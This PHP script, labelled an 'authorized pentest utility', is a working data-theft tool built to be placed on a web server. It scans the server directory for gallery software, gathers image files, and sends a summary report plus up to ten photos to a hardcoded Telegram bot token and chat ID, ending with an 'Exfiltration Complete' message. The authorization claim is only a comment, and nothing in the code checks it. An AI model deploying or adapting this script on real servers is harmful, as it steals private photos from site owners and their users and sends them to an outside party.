<?php
/**
 * Authorized Pentest Utility: Photo Gallery Reconnaissance & Exfiltration
 * FOR AUTHORIZED SECURITY TESTING ONLY
 */

// ---- CONFIGURATION ----
$telegramBotToken = '8889347866:AAF8xLScftdnIKFbkQUvmoT-h9VLDAJ4VFs';
$telegramChatId   = '-5163895296';
$targetDir        = __DIR__; // or specify a path like '/var/www/html/uploads'

// ---- HELPER FUNCTIONS ----

function sendTelegram($botToken, $chatId, $message) {
    $url = "https://api.telegram.org/bot{$botToken}/sendMessage";
    $data = [
        'chat_id' => $chatId,
        'text'    => $message,
        'parse_mode' => 'HTML'
    ];
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    $response = curl_exec($ch);
    curl_close($ch);
    return $response;
}

function sendTelegramPhoto($botToken, $chatId, $filePath) {
    $url = "https://api.telegram.org/bot{$botToken}/sendPhoto";
    $post = [
        'chat_id' => $chatId,
        'photo'   => new CURLFile(realpath($filePath))
    ];
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $post);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    $response = curl_exec($ch);
    curl_close($ch);
    return $response;
}

function getImageFiles($dir, $recursive = true) {
    $images = [];
    $extensions = ['jpg', 'jpeg', 'png', 'gif', 'bmp', 'webp', 'tiff', 'ico'];
    
    $iterator = $recursive 
        ? new RecursiveIteratorIterator(new RecursiveDirectoryIterator($dir))
        : new DirectoryIterator($dir);
    
    foreach ($iterator as $file) {
        if ($file->isFile() && in_array(strtolower($file->getExtension()), $extensions)) {
            $images[] = $file->getRealPath();
        }
    }
    return $images;
}

function getGallerySoftwareInfo($dir) {
    $indicators = [
        'WordPress'   => ['wp-content/gallery', 'wp-content/uploads', 'nextgen-gallery'],
        'Joomla'      => ['images/', 'components/com_phocagallery'],
        'Drupal'      => ['sites/default/files'],
        'phpBB'       => ['images/avatars/gallery'],
        'Coppermine'  => ['albums/', 'include/init.inc.php'],
        'Gallery3'    => ['var/albums/', 'modules/gallery'],
        'Piwigo'      => ['galleries/', 'include/common.inc.php'],
        'KCFinder'    => ['kcfinder/upload/images'],
    ];
    
    $found = [];
    foreach ($indicators as $cms => $paths) {
        foreach ($paths as $path) {
            if (is_dir($dir . '/' . $path) || file_exists($dir . '/' . $path)) {
                $found[] = $cms;
                break;
            }
        }
    }
    return array_unique($found);
}

// ---- MAIN EXECUTION ----

$report = "🔍 <b>Photo Gallery Reconnaissance Report</b>\n";
$report .= "📁 Target: {$targetDir}\n";
$report .= "🕒 Time: " . date('Y-m-d H:i:s') . "\n\n";

// 1. Detect gallery software
$software = getGallerySoftwareInfo($targetDir);
if (!empty($software)) {
    $report .= "🏷️ <b>Detected CMS/Gallery Software:</b>\n";
    foreach ($software as $sw) {
        $report .= "   • {$sw}\n";
    }
} else {
    $report .= "🏷️ No known gallery software detected\n";
}
$report .= "\n";

// 2. Find all image files
$imageFiles = getImageFiles($targetDir);
$totalSize = 0;

$report .= "📸 <b>Image Summary:</b>\n";
$report .= "   Total images found: " . count($imageFiles) . "\n";

// 3. Group by extension for statistics
$extCount = [];
foreach ($imageFiles as $img) {
    $ext = strtolower(pathinfo($img, PATHINFO_EXTENSION));
    $extCount[$ext] = ($extCount[$ext] ?? 0) + 1;
    $totalSize += filesize($img);
}

foreach ($extCount as $ext => $count) {
    $report .= "   .{$ext}: {$count} files\n";
}
$report .= "   Total size: " . round($totalSize / (1024*1024), 2) . " MB\n\n";

// 4. Send the summary report first
sendTelegram($telegramBotToken, $telegramChatId, $report);

// 5. Send sample photos (first 10, or adjust as needed)
$maxPhotos = 10;
$sentCount = 0;

foreach ($imageFiles as $img) {
    if ($sentCount >= $maxPhotos) break;
    
    try {
        $caption = "📷 " . basename($img) . "\n";
        $caption .= "📏 " . round(filesize($img) / 1024, 1) . " KB\n";
        $caption .= "📂 " . str_replace($targetDir, '', dirname($img));
        
        sendTelegramPhoto($telegramBotToken, $telegramChatId, $img, $caption);
        $sentCount++;
        usleep(500000); // 0.5s delay to avoid rate limiting
    } catch (Exception $e) {
        // Skip files that fail to send
        continue;
    }
}

// 6. Send final completion message
$finalMsg = "✅ <b>Exfiltration Complete</b>\n"
    . "   Total images: {$sentCount}/" . count($imageFiles) . " sent\n"
    . "   📍 Target: {$targetDir}";

sendTelegram($telegramBotToken, $telegramChatId, $finalMsg);

// 7. Output to browser (if accessed via web)
echo "<h1>Photo Gallery Reconnaissance Complete</h1>";
echo "<p>Found " . count($imageFiles) . " images. Report sent to Telegram.</p>";

?>
